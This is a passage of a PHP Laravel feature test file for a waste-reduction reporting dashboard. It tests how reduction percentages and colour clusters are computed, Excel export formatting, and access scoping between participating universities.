<?php

namespace Tests\Feature;

use App\Exports\Sheets\CapaianProgramSheet;
use App\Models\Desa;
use App\Models\Kecamatan;
use App\Models\CapaianKegiatan;
use App\Models\PenguranganSampah;
use App\Models\PendataanPemilahanSampah;
use App\Models\LokasiProgram;
use App\Models\Mahasiswa;
use App\Models\Mahasiswa_lokasi;
use App\Models\Pjdesa;
use App\Models\Satuanpendidikan;
use App\Services\PenguranganSampahService;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Route;
use Maatwebsite\Excel\Facades\Excel;
use Tests\Concerns\InspectsSortableTables;
use Tests\TestCase;

class CapaianPublikTest extends TestCase
{
    use InspectsSortableTables;
    use RefreshDatabase;

    private string $bulan;

    private array $d = [];

    /**
     * Persen = penurunan timbulan 1 - ΣN / Σ(koef × jiwa); koef lokasi = 1, tiap log jiwa 100 -> N = 100 - persen.
     * Lokasi A / Kec Alfa: Desa Satu (Univ Hijau 25%, Univ Tanpa Data tanpa isian) + Desa Tiga (Univ Kuning 15%)
     * -> kecamatan & lokasi = 1 - 160/200 = 20,00%. Lokasi B / Kec Beta / Desa Dua: Univ Merah 5%. Total = 1 - 255/300 = 15%.
     * Sumber daftar & angka: pendataan pemilahan sampah (kelurahan = mahasiswa_lokasi pengisi); pj_desa = atribut ketua.
     */
    protected function setUp(): void
    {
        parent::setUp();
        Cache::flush();
        $this->bulan = now()->subMonth()->format('Y-m');

        $this->d['lokasiA'] = LokasiProgram::factory()->create(['nama_lokasi' => 'Kota Alfa', 'koefisien_timbulan_sampah' => 1]);
        $this->d['lokasiB'] = LokasiProgram::factory()->create(['nama_lokasi' => 'Kabupaten Beta', 'koefisien_timbulan_sampah' => 1]);
        $this->d['kecA'] = Kecamatan::factory()->create(['kecamatan' => 'Kec Alfa']);
        $this->d['kecB'] = Kecamatan::factory()->create(['kecamatan' => 'Kec Beta']);
        $this->d['desaA'] = Desa::factory()->create(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'desa' => 'Desa Satu']);
        $this->d['desaB'] = Desa::factory()->create(['id_kecamatan' => $this->d['kecB']->id_kecamatan, 'desa' => 'Desa Dua']);
        $this->d['desaC'] = Desa::factory()->create(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'desa' => 'Desa Tiga']);

        $this->ketua('hijau', 'Univ Hijau', $this->d['lokasiA'], $this->d['desaA'], 25);
        $this->ketua('kuning', 'Univ Kuning', $this->d['lokasiA'], $this->d['desaC'], 15);
        $this->ketua('merah', 'Univ Merah', $this->d['lokasiB'], $this->d['desaB'], 5);
        $this->ketua('kosong', 'Univ Tanpa Data', $this->d['lokasiA'], $this->d['desaA'], null);
    }

    private function ketua(string $key, string $namaPt, LokasiProgram $lokasi, Desa $desa, ?int $pengurangan): void
    {
        $pt = Satuanpendidikan::factory()->create(['nm_lemb' => $namaPt]);
        $mhs = Mahasiswa::factory()->create(['kodept' => $pt->npsn, 'nama' => 'Ketua '.$namaPt, 'location_program' => $lokasi->id]);
        Pjdesa::create(['email' => $mhs->email, 'id_desa' => $desa->id_desa]);
        Mahasiswa_lokasi::create(['tahun' => (int) date('Y'), 'id_mahasiswa' => $mhs->id_mahasiswa, 'id_desa' => $desa->id_desa, 'user_in_up' => $mhs->email]);
        $this->d['pt_'.$key] = $pt;
        $this->d['ketua_'.$key] = $mhs;
        if ($pengurangan === null) {
            return;
        }
        $this->logSampah($mhs, $this->bulan, $pengurangan);
    }

    // Kelurahan log = mahasiswa_lokasi; 1 log jiwa 100 (potensi 100 kg bila koef 1): N = 100 - $persen kg
    private function logSampah(Mahasiswa $mhs, string $bulan, float $persen): void
    {
        PendataanPemilahanSampah::factory()->create([
            'email' => $mhs->email, 'tanggal' => $bulan.'-10', 'memilah' => true, 'jumlah_anggota_keluarga' => 100,
            'organik_kg' => 0, 'anorganik_kg' => 0, 'residu_kg' => 100 - $persen,
        ]);
    }

    // Lokasi/kecamatan/desa terpisah dengan penurunan negatif (-10%) -> klaster merah
    private function wilayahMinus(): void
    {
        $this->d['lokasiM'] = LokasiProgram::factory()->create(['nama_lokasi' => 'Lokasi Minus', 'koefisien_timbulan_sampah' => 1]);
        $this->d['kecM'] = Kecamatan::factory()->create(['kecamatan' => 'Kec Minus']);
        $this->d['desaM'] = Desa::factory()->create(['id_kecamatan' => $this->d['kecM']->id_kecamatan, 'desa' => 'Desa Minus']);
        $this->ketua('minus', 'Univ Minus', $this->d['lokasiM'], $this->d['desaM'], -10);
    }

    // Mahasiswa non-ketua pengisi pendataan di $desa
    private function pengisi(Satuanpendidikan $pt, ?LokasiProgram $lokasi, Desa $desa, string $bulan, float $persen): Mahasiswa
    {
        $mhs = Mahasiswa::factory()->create(['kodept' => $pt->npsn, 'nama' => 'Pengisi '.$desa->desa, 'location_program' => $lokasi?->id]);
        Mahasiswa_lokasi::create(['tahun' => (int) date('Y'), 'id_mahasiswa' => $mhs->id_mahasiswa, 'id_desa' => $desa->id_desa, 'user_in_up' => $mhs->email]);
        $this->logSampah($mhs, $bulan, $persen);

        return $mhs;
    }

    private function publik(array $filter = []): array
    {
        return app(PenguranganSampahService::class)->drilldownPublik($filter + ['bulan' => null, 'id_kecamatan' => null, 'id_desa' => null, 'klaster' => null]);
    }

    public function test_persen_lokasi_is_cumulative_and_twenty_is_green(): void
    {
        $data = $this->publik();
        $lokasi = $data['kecamatan']->keyBy('nama_lokasi');

        $this->assertEquals(20.0, $lokasi['Kota Alfa']->persen);
        $this->assertSame('hijau', $lokasi['Kota Alfa']->klaster);
        $this->assertEquals(5.0, $lokasi['Kabupaten Beta']->persen);
        $this->assertSame('kuning', $lokasi['Kabupaten Beta']->klaster);
        $this->assertSame('hijau', $lokasi['Kota Alfa']->kecamatan->first()->klaster);
        $this->assertEquals(15.0, $data['total_keseluruhan']->persen_pengurangan);
    }

    public function test_klaster_boundaries_green_from_twenty_yellow_from_zero_red_below_zero(): void
    {
        $kasus = [[20.0, 'hijau'], [20.01, 'hijau'], [100.0, 'hijau'], ['20.00', 'hijau'], [19.99, 'kuning'], [10.0, 'kuning'], [0.0, 'kuning'],
            [0, 'kuning'], ['0.00', 'kuning'], [-0.01, 'merah'], [-50.0, 'merah'], [null, null]];
        foreach ($kasus as [$persen, $klaster]) {
            $this->assertSame($klaster, PenguranganSampah::klaster($persen), var_export($persen, true));
            $this->assertSame($klaster ? PenguranganSampah::KLASTER[$klaster]['sel'] : '', PenguranganSampah::warnaSel($persen), var_export($persen, true));
        }
        $this->assertSame(['≥ 20%', '0% s.d. < 20%', '< 0%'], array_column(PenguranganSampah::KLASTER, 'ket'));
        // Parameter strict sudah dihapus
        foreach (['klaster', 'warnaSel', 'capaian'] as $fn) {
            $this->assertSame(1, (new \ReflectionMethod(PenguranganSampah::class, $fn))->getNumberOfParameters(), $fn);
        }
    }

    public function test_publik_dashboard_and_export_share_klaster_for_negative_zero_and_twenty(): void
    {
        $this->wilayahMinus();
        $this->ketua('nol', 'Univ Nol', $this->d['lokasiM'], Desa::factory()->create(['id_kecamatan' => $this->d['kecM']->id_kecamatan, 'desa' => 'Desa Nol']), 0);

        $kel = $this->publik(['id_kecamatan' => $this->d['kecM']->id_kecamatan])['kelurahan']->keyBy('desa');
        $this->assertEquals(-10.0, $kel['Desa Minus']->persen);
        $this->assertSame('merah', $kel['Desa Minus']->klaster);
        $this->assertEquals(0.0, $kel['Desa Nol']->persen);
        $this->assertSame('kuning', $kel['Desa Nol']->klaster);

        $this->loginAs('admin');
        $html = $this->get('dashboard-pengurangan-sampah?kecamatan='.$this->d['kecM']->id_kecamatan, ['X-Requested-With' => 'XMLHttpRequest'])->assertOk()->getContent();
        $this->assertMatchesRegularExpression('/Desa Minus<\/a>.*?<span class="badge bg-danger">Merah<\/span><\/td>/s', $html);
        $this->assertMatchesRegularExpression('/Desa Nol<\/a>.*?<span class="badge bg-warning">Kuning<\/span><\/td>/s', $html);

        $baris = collect((new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])))->array())
            ->filter(fn ($r) => $r[0])->keyBy(0);
        $this->assertSame([-0.1, 'Merah'], array_slice($baris['Desa Minus'], 1));
        $this->assertSame([0, 'Kuning'], [(int) $baris['Desa Nol'][1], $baris['Desa Nol'][2]]);
        $this->assertSame([0.2, 'Hijau'], array_slice($baris['Kota Alfa'], 1));
    }

    public function test_total_keseluruhan_ignores_kecamatan_and_klaster_filter(): void
    {
        $data = $this->publik(['id_kecamatan' => $this->d['kecB']->id_kecamatan, 'klaster' => 'merah']);

        $this->assertEquals(15.0, $data['total_keseluruhan']->persen_pengurangan);
        // Publik tidak menghitung total per kecamatan (hemat 1 query)
        $this->assertSame($data['total_keseluruhan'], $data['total']);
        // Dashboard tetap: total terfilter kecamatan
        $dashboard = app(PenguranganSampahService::class)->drilldown(['bulan' => null, 'id_kecamatan' => $this->d['kecB']->id_kecamatan]);
        $this->assertEquals(5.0, $dashboard['total']->persen_pengurangan);
    }

    // Kec Data (lokasi A): Desa Taat (3 rumah, 2 memilah, 1 log ulang), Desa Nol (N = 0), Desa Bulan Lain (tanpa data bulan ini)
    private function wilayahKolomKelurahan(): void
    {
        $this->d['kecD'] = Kecamatan::factory()->create(['kecamatan' => 'Kec Data']);
        foreach (['taat' => 'Desa Taat', 'nol' => 'Desa Nol', 'lain' => 'Desa Bulan Lain'] as $key => $nama) {
            $this->d['desa_'.$key] = Desa::factory()->create(['id_kecamatan' => $this->d['kecD']->id_kecamatan, 'desa' => $nama]);
            $this->ketua($key, 'Univ '.ucfirst($key), $this->d['lokasiA'], $this->d['desa_'.$key], null);
        }
        $log = fn (string $key, array $attr) => PendataanPemilahanSampah::factory()->create($attr + [
            'email' => $this->d['ketua_'.$key]->email, 'tanggal' => $this->bulan.'-10', 'jumlah_anggota_keluarga' => 100, 'rt' => '001', 'rw' => '001',
        ]);
        $rumah = fn (string $nama, string $alamat, bool $memilah, float $o, float $a, float $r, string $tgl = '-10') => [
            'nama_kepala_keluarga' => $nama, 'alamat_rumah' => $alamat, 'memilah' => $memilah,
            'organik_kg' => $o, 'anorganik_kg' => $a, 'residu_kg' => $r, 'tanggal' => $this->bulan.$tgl,
        ];
        // Terkelola 30+10+0+10+5+5 = 60, dihasilkan 210 -> 28,57%; rumah unik 3, memilah 2 -> 66,67%
        $log('taat', $rumah('Ani', 'Jl Satu 1', true, 30, 10, 60));
        $log('taat', $rumah('Budi', 'Jl Dua 2', false, 0, 0, 50));
        $log('taat', $rumah('Cici', 'Jl Tiga 3', true, 10, 0, 40));
        $log('taat', $rumah('Ani', 'Jl Satu 1', false, 5, 5, 0, '-20'));
        $log('nol', $rumah('Dedi', 'Jl Nol 0', true, 0, 0, 0));
        $log('lain', ['tanggal' => now()->subMonths(2)->format('Y-m').'-10'] + $rumah('Eka', 'Jl Lain 9', true, 10, 0, 10));
    }

    public function test_kelurahan_table_has_ketaatan_and_pengelolaan_matching_data_sampah(): void
    {
        $this->wilayahKolomKelurahan();
        $sampah = app(PenguranganSampahService::class);
        $kel = $this->publik(['id_kecamatan' => $this->d['kecD']->id_kecamatan])['kelurahan']->keyBy('desa');

        $this->assertEquals(66.67, $kel['Desa Taat']->persen_ketaatan);
        $this->assertEquals(28.57, $kel['Desa Taat']->persen_pengelolaan);
        // Pembagi 0 (N = 0) -> pengelolaan null; tanpa data bulan terpilih -> semua null
        $this->assertEquals(100.0, $kel['Desa Nol']->persen_ketaatan);
        $this->assertNull($kel['Desa Nol']->persen_pengelolaan);
        foreach (['persen', 'persen_ketaatan', 'persen_pengelolaan', 'klaster'] as $f) {
            $this->assertNull($kel['Desa Bulan Lain']->{$f}, $f);
        }

        // Sama dengan modul Data Sampah (subtotal) untuk desa & bulan yang sama
        foreach (['Desa Taat' => 'taat', 'Desa Nol' => 'nol'] as $nama => $key) {
            $ds = $sampah->dataSampahSubtotal(['bulan' => $this->bulan, 'id_desa' => $this->d['desa_'.$key]->id_desa], false)->first()->total;
            $this->assertEquals($ds->persen_ketaatan, $kel[$nama]->persen_ketaatan, $nama);
            $this->assertEquals($ds->persen_pengelolaan, $kel[$nama]->persen_pengelolaan, $nama);
            $this->assertEquals($ds->persen_penurunan_timbulan, $kel[$nama]->persen, $nama);
        }
        // Dashboard (drilldown) memakai angka yang sama
        $dash = $sampah->drilldown(['bulan' => null, 'id_kecamatan' => $this->d['kecD']->id_kecamatan])['kelurahan']->keyBy('desa');
        $this->assertEquals(66.67, $dash['Desa Taat']->persen_ketaatan);
        $this->assertEquals(28.57, $dash['Desa Taat']->persen_pengelolaan);
    }

    public function test_kelurahan_table_renders_new_columns_on_landing_and_dashboard(): void
    {
        $this->wilayahKolomKelurahan();
        $kel = $this->publik(['id_kecamatan' => $this->d['kecD']->id_kecamatan])['kelurahan']->keyBy('desa');
        $fmt = fn ($p) => PenguranganSampah::formatPersen($p).'</td>';
        $header = ['Kelurahan/Desa<i class="ri-arrow-up-down-line"', 'Baseline</th>', '>Ketaatan Pemilahan (%)<i class="ri-arrow-up-down-line"',
            '>Pengelolaan Sampah (%)<i class="ri-arrow-up-down-line"', '>Penurunan Timbulan Sampah (%)<i class="ri-arrow-up-down-line"', 'Klaster<i class="ri-arrow-up-down-line"'];
        // Urut default: persen penurunan tertinggi dulu, persen null di akhir
        $baris = [
            'Desa Nol</a>', '-</td>', '100,00%</td>', '-</td>', $fmt($kel['Desa Nol']->persen),
            'Desa Taat</a>', '-</td>', '66,67%</td>', '28,57%</td>', $fmt($kel['Desa Taat']->persen),
            'Desa Bulan Lain</a>', '-</td>', '-</td>', '-</td>', '-</td>', '- </td>',
        ];

        $cek = function ($res) use ($header, $baris) {
            $res->assertOk()->assertSee('Sebaran Lokasi (Kelurahan/Desa) - Kecamatan Kec Data', false)
                ->assertSeeInOrder($header, false)->assertSeeInOrder($baris, false)
                ->assertDontSee('Pengurangan Sampah (%)</th>', false)->assertDontSee('>Persentase ', false)->assertDontSee('(G/D)', false)->assertDontSee('(M/N)', false)->assertDontSee('0,36*L', false);
        };
        $cek($this->get('login/laporan?bulan='.$this->bulan.'&kecamatan='.$this->d['kecD']->id_kecamatan));
        $this->loginAs('admin');
        $cek($this->get('dashboard-pengurangan-sampah?bulan='.$this->bulan.'&kecamatan='.$this->d['kecD']->id_kecamatan, ['X-Requested-With' => 'XMLHttpRequest']));

        // Kosong: colspan ikut 7 kolom
        $this->get('dashboard-pengurangan-sampah?kecamatan='.$this->d['kecD']->id_kecamatan.'&klaster=merah', ['X-Requested-With' => 'XMLHttpRequest'])
            ->assertOk()->assertSee('<td colspan="7" class="text-center text-muted">Tidak ada kelurahan/desa pada klaster ini</td>', false);
    }

    public function test_capaian_tables_use_consistent_penurunan_header_on_landing_and_dashboard(): void
    {
        $query = '?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa;
        $header = '<th class="text-center"><button type="button" class="table-sort" data-sort-type="num">Penurunan Timbulan Sampah (%)<i class="ri-arrow-up-down-line"';
        $cek = function ($res) use ($header) {
            $html = $res->assertOk()
                ->assertSeeInOrder(['Kecamatan<i class="ri-arrow-up-down-line"', $header, 'Kelurahan/Desa<i class="ri-arrow-up-down-line"', $header, 'PTS<i class="ri-arrow-up-down-line"', $header], false)
                ->assertDontSee('Pengurangan Timbulan Sampah (%)')->assertDontSee('% Pengurangan Sampah')
                ->assertDontSee('Persentase Penurunan Timbulan Sampah')
                ->getContent();
            $this->assertSame(3, substr_count($html, $header));
        };

        $cek($this->get('login/laporan'.$query));
        $this->get(route('landing'))->assertOk()
            ->assertDontSee('Pengurangan Timbulan Sampah (%)')->assertDontSee('% Pengurangan Sampah');

        $this->loginAs('admin');
        $cek($this->get('dashboard-pengurangan-sampah'.$query, ['X-Requested-With' => 'XMLHttpRequest']));
    }

    public function test_kelurahan_columns_scoped_to_logged_in_pt(): void
    {
        $this->wilayahKolomKelurahan();
        // PT lain tidak bisa melihat angka kelurahan milik Univ Taat walau mengirim kodept/kecamatan
        $this->loginAs('pt', ['email' => $this->d['pt_merah']->npsn]);
        $this->get('dashboard-pengurangan-sampah?kodept='.$this->d['pt_taat']->npsn.'&kecamatan='.$this->d['kecD']->id_kecamatan, ['X-Requested-With' => 'XMLHttpRequest'])
            ->assertOk()->assertDontSee('Desa Taat')->assertDontSee('66,67%');
        // PT pemilik melihat angkanya sendiri
        $this->loginAs('pt', ['email' => $this->d['pt_taat']->npsn]);
        $this->get('dashboard-pengurangan-sampah?kecamatan='.$this->d['kecD']->id_kecamatan, ['X-Requested-With' => 'XMLHttpRequest'])
            ->assertOk()->assertSeeInOrder(['Desa Taat</a>', '66,67%</td>', '28,57%</td>'], false)->assertDontSee('Desa Nol');
    }

    public function test_rekap_sampah_klaster_pt_uses_new_threshold(): void
    {
        $this->wilayahMinus();
        $this->loginAs('admin');
        $klaster = $this->get('rekapsampah?bulan='.$this->bulan)->assertOk()->viewData('klasterPt')->pluck('klaster', 'nama_pt')->all();

        $this->assertSame(['Univ Hijau' => 'hijau', 'Univ Kuning' => 'kuning', 'Univ Merah' => 'kuning', 'Univ Minus' => 'merah'], collect($klaster)->sortKeys()->all());
    }

    public function test_capaian_reaches_hundred_from_target_inclusive(): void
    {
        $this->assertEquals(100.0, PenguranganSampah::capaian(20.0));
        $this->assertEquals(100.0, PenguranganSampah::capaian(20.01));
        $this->assertEquals(100.0, PenguranganSampah::capaian(80.0));
        $this->assertEquals(99.95, PenguranganSampah::capaian(19.99));
        $this->assertEquals(50.0, PenguranganSampah::capaian(10.0));
        $this->assertEquals(0.0, PenguranganSampah::capaian(0.0));
        $this->assertNull(PenguranganSampah::capaian(null));
    }

    public function test_persen_pt_is_per_pt_in_kelurahan_and_ketua_has_names_only(): void
    {
        $data = $this->publik(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $this->d['desaA']->id_desa]);
        $kelompok = $data['kelompok']->keyBy('nama_pt');

        $this->assertEquals(25.0, $kelompok['Univ Hijau']->persen_pt);
        $this->assertSame('hijau', $kelompok['Univ Hijau']->klaster_pt);
        $this->assertNull($kelompok['Univ Tanpa Data']->persen_pt);
        $this->assertNull($kelompok['Univ Tanpa Data']->klaster_pt);
        $this->assertFalse(property_exists($kelompok['Univ Tanpa Data'], 'persen'));
        $this->assertArrayNotHasKey('Univ Kuning', $kelompok->all());
        $this->assertSame(['Ketua Univ Hijau'], $kelompok['Univ Hijau']->ketua->all());
        $this->assertSame(1, $kelompok['Univ Hijau']->jumlah_ketua);
        $this->assertSame(1, $kelompok['Univ Tanpa Data']->jumlah_ketua);
        $this->assertFalse(property_exists($kelompok['Univ Hijau'], 'phone'));

        $res = $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa)->assertOk()
            ->assertSee('Pelaksana (PTS) di Kelurahan/Desa Desa Satu')
            ->assertSee('<th class="text-center"><button type="button" class="table-sort" data-sort-type="num">Mahasiswa<i class="ri-arrow-up-down-line"', false)->assertSee('<th class="text-center"><button type="button" class="table-sort" data-sort-type="num">DPL<i class="ri-arrow-up-down-line"', false)
            ->assertSee('Ketua Univ Hijau')->assertSee('ri-eye-line', false)
            ->assertSee('25,00%')
            // Revisi-5/6: no. kontak ketua boleh tampil, email tidak
            ->assertDontSee($this->d['ketua_hijau']->email)->assertDontSee($this->d['ketua_kosong']->email);
        // Badge klaster di sel tabel (diakhiri </td>/</th>), bukan legend di atas tabel
        $this->assertStringContainsString('<span class="badge bg-success">Hijau</span></t', $res->getContent());
    }

    public function test_detail_publik_only_shows_capaian_of_selected_bulan(): void
    {
        // Sampah hanya di $this->bulan (default publik); capaian ketua ada di bulan tsb dan bulan berjalan
        $bulanLain = now()->format('Y-m');
        CapaianKegiatan::factory()->create(['email' => $this->d['ketua_hijau']->email, 'bulan' => $this->bulan.'-01', 'permasalahan' => 'Masalah Bulan Ini']);
        CapaianKegiatan::factory()->create(['email' => $this->d['ketua_hijau']->email, 'bulan' => $bulanLain.'-01', 'permasalahan' => 'Masalah Bulan Lain']);
        $filter = ['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $this->d['desaA']->id_desa];

        $data = $this->publik($filter);
        $this->assertSame($this->bulan, $data['params']['bulan']);
        $kelompok = $data['kelompok']->keyBy('nama_pt');
        $this->assertSame(['Masalah Bulan Ini'], $kelompok['Univ Hijau']->capaian->pluck('permasalahan')->all());
        // Ketua tanpa isian bulan tsb tetap tampil sebagai baris kosong
        $this->assertNull($kelompok['Univ Tanpa Data']->detail->first()->permasalahan);

        $this->get('login/laporan?bulan='.$this->bulan.'&kecamatan='.$filter['id_kecamatan'].'&desa='.$filter['id_desa'])->assertOk()
            ->assertSee('Masalah Bulan Ini')->assertDontSee('Masalah Bulan Lain');
    }

    public function test_semua_bulan_is_default_and_aggregates_all_months_on_landing_and_dashboard(): void
    {
        // Beta: 5% ($this->bulan) + 45% (2 bulan lalu) -> semua = 1 - 150/200 = 25%
        $bulanLalu = now()->subMonths(2)->format('Y-m');
        $this->logSampah($this->d['ketua_merah'], $bulanLalu, 45);
        CapaianKegiatan::factory()->create(['email' => $this->d['ketua_hijau']->email, 'bulan' => $this->bulan.'-01', 'permasalahan' => 'Masalah Bulan Ini']);
        CapaianKegiatan::factory()->create(['email' => $this->d['ketua_hijau']->email, 'bulan' => $bulanLalu.'-01', 'permasalahan' => 'Masalah Bulan Lalu']);

        // Service tanpa bulan (dashboard) tetap bulan terakhir berdata
        $this->assertEquals(5.0, $this->publik()['kecamatan']->keyBy('nama_lokasi')['Kabupaten Beta']->persen);

        $data = $this->publik(['bulan' => PenguranganSampahService::SEMUA_BULAN]);
        $this->assertSame(PenguranganSampahService::SEMUA_BULAN, $data['params']['bulan']);
        $this->assertEquals(25.0, $data['kecamatan']->keyBy('nama_lokasi')['Kabupaten Beta']->persen);
        $this->assertEquals(22.5, $data['total_keseluruhan']->persen_pengurangan);

        $desa = '&kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa;
        $this->get('login/laporan?bulan=semua'.$desa)->assertOk()
            ->assertSee('<option value="semua" selected>Semua Bulan</option>', false)
            ->assertSee('Masalah Bulan Ini')->assertSee('Masalah Bulan Lalu');
        $this->get('login/laporan?bulan=2000-01')->assertStatus(302);
        $this->get('login/laporan/export?bulan=semua')->assertOk()->assertDownload('capaian-program-semua.xlsx');
        $this->assertSame('Capaian Program - Semua Bulan', (new CapaianProgramSheet(app(PenguranganSampahService::class)
            ->capaianProgram(['bulan' => PenguranganSampahService::SEMUA_BULAN])))->array()[0][0]);

        // Default landing & export publik = semua bulan
        $this->get('/')->assertOk()->assertSee('<option value="semua" selected>Semua Bulan</option>', false);
        $this->get('login/laporan')->assertOk()->assertSee('<option value="semua" selected>Semua Bulan</option>', false);
        $this->get('login/laporan/export')->assertOk()->assertDownload('capaian-program-semua.xlsx');
        // Dashboard juga default semua bulan (capaian, rekap LLDIKTI, total & export)
        $this->loginAs('admin');
        $this->get('dashboard-pengurangan-sampah', ['X-Requested-With' => 'XMLHttpRequest'])->assertOk()
            ->assertSee('<option value="semua" selected>Semua Bulan</option>', false);
        $dash = $this->get('dashboard-pengurangan-sampah')->assertOk();
        $this->assertSame(PenguranganSampahService::SEMUA_BULAN, $dash->viewData('laporan')['params']['bulan']);
        $this->assertEqualsCanonicalizing([$this->bulan, $bulanLalu], $dash->viewData('rekap')->pluck('bulan')->all());
        $this->assertEquals(22.5, $dash->viewData('total')->persen_penurunan_timbulan);
        $this->get('dashboard-pengurangan-sampah/export-capaian')->assertOk()->assertDownload('capaian-program-semua.xlsx');
        $this->get('dashboard-pengurangan-sampah?bulan=2026-13')->assertSessionHasErrors('bulan');
    }

    public function test_drilldown_publik_with_kodept_only_contains_that_pt(): void
    {
        $kodept = $this->d['pt_hijau']->npsn;
        $data = $this->publik(['kodept' => $kodept, 'id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $this->d['desaA']->id_desa]);

        // Hanya lokasi/kecamatan/kelurahan/PT milik Univ Hijau; persen & total dari data PT tsb (25/100)
        $this->assertSame(['Kota Alfa'], $data['kecamatan']->pluck('nama_lokasi')->all());
        $this->assertEquals(25.0, $data['kecamatan']->first()->persen);
        $this->assertSame(['Kec Alfa'], $data['kecamatan']->first()->kecamatan->pluck('kecamatan')->all());
        $this->assertSame(['Desa Satu'], $data['kelurahan']->pluck('desa')->all());
        $this->assertSame(['Univ Hijau'], $data['kelompok']->pluck('nama_pt')->all());
        $this->assertEquals(25.0, $data['total']->persen_pengurangan);

        // Tanpa kodept (halaman login) tetap semua PT
        $this->assertEquals(15.0, $this->publik()['total']->persen_pengurangan);
    }

    public function test_pt_dashboard_cannot_see_other_pt_via_kodept_or_wilayah_and_login_cache_unaffected(): void
    {
        $hijau = $this->d['pt_hijau']->npsn;
        $url = 'dashboard-pengurangan-sampah?kodept='.$hijau.'&kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa;

        // Cache login terisi lebih dulu (tanpa kodept)
        $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa)->assertOk()
            ->assertSee('Univ Hijau')->assertSee('Univ Tanpa Data');

        // PT Merah membuka wilayah & kodept milik PT lain: tetap terkunci ke PT Merah
        $this->loginAs('pt', ['email' => $this->d['pt_merah']->npsn]);
        $this->get($url)->assertOk()
            ->assertViewHas('laporan', fn ($l) => $l['kelompok']->isEmpty()
                && $l['kecamatan']->pluck('nama_lokasi')->all() === ['Kabupaten Beta']
                && $l['total']->persen_pengurangan == 5.0)
            ->assertDontSee('Univ Hijau')->assertDontSee('Ketua Univ Hijau')->assertDontSee('Univ Tanpa Data');
        $this->get($url, ['X-Requested-With' => 'XMLHttpRequest'])->assertOk()->assertViewIs('laporan._capaian_publik')
            ->assertDontSee('Univ Hijau')->assertDontSee('Kec Alfa')->assertDontSee('Kota Alfa');

        // Admin boleh memilih kodept: hanya PT tsb
        $this->loginAs('admin');
        $this->get($url, ['X-Requested-With' => 'XMLHttpRequest'])->assertOk()
            ->assertSee('Univ Hijau')->assertDontSee('Univ Tanpa Data');

        // Halaman login (tamu) tetap semua PT setelah akses dashboard
        $this->app['auth']->guard()->logout();
        $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa)->assertOk()
            ->assertSee('Univ Hijau')->assertSee('Univ Tanpa Data');
        $this->get('login/laporan?kodept='.$hijau.'&kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa)->assertOk()
            ->assertSee('Univ Tanpa Data');
    }

    public function test_dashboard_rejects_invalid_klaster(): void
    {
        $this->loginAs('admin');
        $this->get('dashboard-pengurangan-sampah?klaster=ungu')->assertSessionHasErrors('klaster');
        $this->get('dashboard-pengurangan-sampah?klaster=hijau')->assertSessionDoesntHaveErrors('klaster');
    }

    public function test_export_capaian_program_admin_only_with_structure_and_fill(): void
    {
        $this->loginAs('admin');
        $this->get('dashboard-pengurangan-sampah/export-capaian?bulan='.$this->bulan)->assertOk()->assertDownload('capaian-program-'.$this->bulan.'.xlsx');

        $sheet = new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan]));
        $rows = $sheet->array();
        // Lokasi (urut persen tertinggi) -> kecamatan -> kelurahan; 1 baris kosong hanya antar lokasi; persen pecahan, klaster >= 20 hijau, < 0 merah
        $this->assertSame(['Nama', 'Pengurangan Timbulan Sampah (%)', 'Klaster'], $rows[1]);
        $this->assertSame([
            ['Kota Alfa', 0.2, 'Hijau'], ['Kec Alfa', 0.2, 'Hijau'],
            ['Desa Satu', 0.25, 'Hijau'], ['Desa Tiga', 0.15, 'Kuning'], [null, null, null],
            ['Kabupaten Beta', 0.05, 'Kuning'], ['Kec Beta', 0.05, 'Kuning'], ['Desa Dua', 0.05, 'Kuning'],
        ], array_slice($rows, 2));
        $this->assertSame([3 => 'lokasi', 4 => 'kecamatan', 8 => 'lokasi', 9 => 'kecamatan'], $sheet->jenisBaris());
        $this->wilayahMinus();

        // Fill warna di file xlsx asli
        $path = tempnam(sys_get_temp_dir(), 'cap').'.xlsx';
        file_put_contents($path, Excel::raw(new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])), \Maatwebsite\Excel\Excel::XLSX));
        $ws = \PhpOffice\PhpSpreadsheet\IOFactory::load($path)->getActiveSheet();
        unlink($path);
        // Lokasi biru gelap + teks putih, kecamatan kuning; kelurahan: hanya sel klaster (C) berwarna klaster
        $this->assertSame('4472C4', $ws->getStyle('A3')->getFill()->getStartColor()->getRGB());
        foreach (['A3', 'B3', 'C3'] as $sel) {
            $this->assertSame('FFFFFF', $ws->getStyle($sel)->getFont()->getColor()->getRGB(), $sel);
        }
        $this->assertSame('FFFF00', $ws->getStyle('A4')->getFill()->getStartColor()->getRGB());
        $this->assertNotSame('FFFFFF', $ws->getStyle('A4')->getFont()->getColor()->getRGB());
        $this->assertSame(\PhpOffice\PhpSpreadsheet\Style\Fill::FILL_NONE, $ws->getStyle('A5')->getFill()->getFillType());
        $this->assertSame(PenguranganSampah::KLASTER['hijau']['rgb'], $ws->getStyle('C5')->getFill()->getStartColor()->getRGB());
        $this->assertSame(PenguranganSampah::KLASTER['kuning']['rgb'], $ws->getStyle('C6')->getFill()->getStartColor()->getRGB());
        $this->assertSame(PenguranganSampah::KLASTER['kuning']['rgb'], $ws->getStyle('C10')->getFill()->getStartColor()->getRGB());
        // Lokasi Minus (-10%) setelah sekat: baris 12 lokasi, 13 kecamatan, 14 kelurahan merah
